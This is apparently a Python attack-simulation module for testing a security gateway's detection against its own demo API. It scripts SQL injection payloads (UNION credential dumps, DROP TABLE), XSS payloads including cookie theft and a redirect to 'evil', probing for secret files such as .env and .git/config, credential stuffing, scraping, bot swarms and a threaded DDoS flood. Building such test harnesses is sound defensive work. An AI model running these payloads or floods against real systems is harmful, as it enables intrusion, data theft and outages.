"""Attack Simulation Framework.

Every function here generates *real* HTTP traffic against the XAEGIS-protected
API. Nothing is faked at the dashboard level — each call traverses the full
security pipeline and lands in the forensic log. Distinct `X-Client-Id` headers
let the gateway track each simulated actor independently.
"""
from __future__ import annotations

import random
import threading
import time
import uuid

import requests

import config

BASE = config.API_BASE_URL
TIMEOUT = 5

HUMAN_UAS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64; rv:125.0) Gecko/20100101 Firefox/125.0",
]
BOT_UAS = ["python-requests/2.31", "curl/8.4.0", "sqlmap/1.8", "Scrapy/2.11", "Go-http-client/1.1"]


def _cid(prefix: str) -> str:
    return f"{prefix}-{uuid.uuid4().hex[:6]}"


def _send(method: str, path: str, client_id: str, ua: str,
          json=None, headers=None) -> int:
    h = {"X-Client-Id": client_id, "User-Agent": ua}
    if headers:
        h.update(headers)
    try:
        resp = requests.request(method, f"{BASE}{path}", json=json, headers=h, timeout=TIMEOUT)
        return resp.status_code
    except requests.RequestException:
        return 0


# --------------------------------------------------------------------------- #
# 1. Normal user
# --------------------------------------------------------------------------- #
def simulate_normal_user(sessions: int = 1) -> dict:
    sent = 0
    for _ in range(sessions):
        cid = _cid("user")
        ua = random.choice(HUMAN_UAS)
        _send("GET", "/products", cid, ua); sent += 1
        time.sleep(random.uniform(0.4, 0.9))
        _send("GET", f"/products/{random.randint(1, 10)}", cid, ua); sent += 1
        time.sleep(random.uniform(0.4, 0.9))
        _send("POST", "/search", cid, ua, json={"query": random.choice(["firewall", "siem", "usb", "license"])}); sent += 1
        time.sleep(random.uniform(0.4, 0.9))
        login = _send("POST", "/auth/login", cid, ua, json={"username": "analyst", "password": "soc2024"}); sent += 1
        time.sleep(random.uniform(0.3, 0.7))
        _send("POST", "/feedback", cid, ua, json={"name": "Sam", "message": "Great product, fast delivery!", "rating": 5}); sent += 1
    return {"attack": "Normal User", "requests": sent, "clients": sessions}


# --------------------------------------------------------------------------- #
# 2. SQL Injection
# --------------------------------------------------------------------------- #
def sql_injection(rounds: int = 6) -> dict:
    cid = _cid("sqli")
    ua = "sqlmap/1.8"
    payloads = [
        "' OR 1=1 --",
        "1' UNION SELECT username,password FROM users --",
        "'; DROP TABLE products; --",
        "admin' --",
        "' OR 'a'='a",
        "1; SELECT * FROM information_schema.tables --",
    ]
    sent = 0
    for i in range(rounds):
        p = payloads[i % len(payloads)]
        _send("POST", "/search", cid, ua, json={"query": p}); sent += 1
        _send("POST", "/auth/login", cid, ua, json={"username": p, "password": "x"}); sent += 1
        time.sleep(0.1)
    return {"attack": "SQL Injection", "requests": sent, "clients": 1}


# --------------------------------------------------------------------------- #
# 3. Cross-Site Scripting
# --------------------------------------------------------------------------- #
def xss_attack(rounds: int = 6) -> dict:
    cid = _cid("xss")
    ua = random.choice(BOT_UAS)
    payloads = [
        "<script>alert('xss')</script>",
        "<img src=x onerror=alert(document.cookie)>",
        "javascript:document.location='http://evil'",
        "<iframe src=javascript:alert(1)>",
        "<svg/onload=alert(1)>",
        "<body onload=alert('p0wn')>",
    ]
    sent = 0
    for i in range(rounds):
        p = payloads[i % len(payloads)]
        _send("POST", "/feedback", cid, ua, json={"name": "attacker", "message": p, "rating": 1}); sent += 1
        time.sleep(0.1)
    return {"attack": "Cross-Site Scripting", "requests": sent, "clients": 1}


# --------------------------------------------------------------------------- #
# 4. Directory Enumeration
# --------------------------------------------------------------------------- #
def directory_enumeration() -> dict:
    cid = _cid("enum")
    ua = "Nikto/2.5"
    paths = [
        "/admin", "/admin/debug", "/admin/users", "/admin/reports",
        "/internal/config", "/internal/secrets", "/debug/console",
        "/.env", "/.git/config", "/wp-admin", "/backup.zip", "/api/v1/keys",
    ]
    sent = 0
    for p in paths:
        _send("GET", p, cid, ua); sent += 1
        time.sleep(0.08)
    return {"attack": "Directory Enumeration", "requests": sent, "clients": 1}


# --------------------------------------------------------------------------- #
# 5. Credential Stuffing
# --------------------------------------------------------------------------- #
def credential_stuffing(attempts: int = 15) -> dict:
    cid = _cid("creds")
    ua = "python-requests/2.31"
    users = ["admin", "root", "analyst", "test", "operator", "superuser"]
    pwds = ["123456", "password", "admin", "letmein", "qwerty", "root"]
    sent = 0
    for i in range(attempts):
        _send("POST", "/auth/login", cid, ua,
              json={"username": random.choice(users), "password": random.choice(pwds)})
        sent += 1
        time.sleep(0.05)
    return {"attack": "Credential Stuffing", "requests": sent, "clients": 1}


# --------------------------------------------------------------------------- #
# 6. API Scraping
# --------------------------------------------------------------------------- #
def api_scraping(passes: int = 3) -> dict:
    cid = _cid("scraper")
    ua = "Scrapy/2.11"
    sent = 0
    for _ in range(passes):
        _send("GET", "/products", cid, ua); sent += 1
        time.sleep(0.3)
        for pid in range(1, 11):
            _send("GET", f"/products/{pid}", cid, ua); sent += 1
            time.sleep(0.3)  # paced crawl: fast for a human, slow vs. a flood
    return {"attack": "API Scraping", "requests": sent, "clients": 1}


# --------------------------------------------------------------------------- #
# 7. Bot Swarm
# --------------------------------------------------------------------------- #
def bot_swarm(bots: int = 8, hits: int = 6) -> dict:
    counter = {"sent": 0}
    lock = threading.Lock()

    def _bot():
        cid = _cid("bot")
        ua = random.choice(BOT_UAS)
        local = 0
        for _ in range(hits):
            _send("GET", random.choice(["/products", "/search", "/products/1"]), cid, ua,
                  json={"query": "x"} if random.random() < 0.3 else None)
            local += 1
            time.sleep(random.uniform(0.02, 0.08))
        with lock:
            counter["sent"] += local

    threads = [threading.Thread(target=_bot) for _ in range(bots)]
    for t in threads:
        t.start()
    for t in threads:
        t.join()
    return {"attack": "Bot Swarm", "requests": counter["sent"], "clients": bots}


# --------------------------------------------------------------------------- #
# 8. DDoS Burst
# --------------------------------------------------------------------------- #
def ddos_burst(total: int = 150, workers: int = 5) -> dict:
    counter = {"sent": 0}
    lock = threading.Lock()
    per = max(1, total // workers)

    def _flood():
        cid = _cid("ddos")  # each worker = a distinct flooding source
        ua = "Go-http-client/1.1"
        local = 0
        for _ in range(per):
            _send("GET", "/products", cid, ua)
            local += 1
        with lock:
            counter["sent"] += local

    threads = [threading.Thread(target=_flood) for _ in range(workers)]
    for t in threads:
        t.start()
    for t in threads:
        t.join()
    return {"attack": "DDoS Burst", "requests": counter["sent"], "clients": workers}


# --------------------------------------------------------------------------- #
# 9. Mixed Attack Campaign
# --------------------------------------------------------------------------- #
def mixed_campaign() -> dict:
    results = []
    # A blend of everything, kept smaller so it finishes promptly.
    results.append(simulate_normal_user(1))
    results.append(sql_injection(3))
    results.append(xss_attack(3))
    results.append(directory_enumeration())
    results.append(credential_stuffing(8))
    results.append(bot_swarm(5, 4))
    results.append(ddos_burst(60, 6))
    total = sum(r["requests"] for r in results)
    return {"attack": "Mixed Attack Campaign", "requests": total, "clients": "multiple", "breakdown": results}


ATTACKS = {
    "Simulate Normal User": lambda: simulate_normal_user(2),
    "Launch SQL Injection": lambda: sql_injection(6),
    "Launch XSS Attack": lambda: xss_attack(6),
    "Launch Directory Enumeration": directory_enumeration,
    "Launch Credential Stuffing": lambda: credential_stuffing(15),
    "Launch API Scraper": lambda: api_scraping(3),
    "Launch Bot Swarm": lambda: bot_swarm(8, 6),
    "Launch DDoS Burst": lambda: ddos_burst(150, 5),
    "Launch Mixed Attack Campaign": mixed_campaign,
}
